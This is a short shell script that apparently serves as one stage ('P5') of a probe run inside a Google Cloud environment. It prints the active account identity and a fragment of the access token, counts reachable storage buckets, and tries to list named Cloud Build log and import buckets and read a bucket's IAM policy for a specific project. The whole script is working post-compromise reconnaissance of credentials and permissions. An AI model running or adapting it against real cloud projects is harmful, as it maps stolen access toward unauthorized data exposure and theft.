#!/bin/sh
echo P5START
id
echo WHOAMI=$(gcloud auth list --filter=status:ACTIVE --format='value(account)')
echo TOK=$(gcloud auth print-access-token | cut -c1-6)
echo NBUCKETS=$(gcloud storage ls 2>/dev/null | wc -l)
echo LOGS=$(gcloud storage ls gs://159463683703-global-cloudbuild-logs 2>&1 | head -c 100 | tr -d '\n')
echo IMPORTC=$(gcloud storage ls gs://159463683703_962790937_us_import_content 2>&1 | head -c 100 | tr -d '\n')
echo BUCKETIAM=$(gcloud storage buckets get-iam-policy gs://adc-6e4e0ac5-784f-4caf-9085-e0e5686b087f 2>&1 | head -c 160 | tr -d '\n')
echo P5END
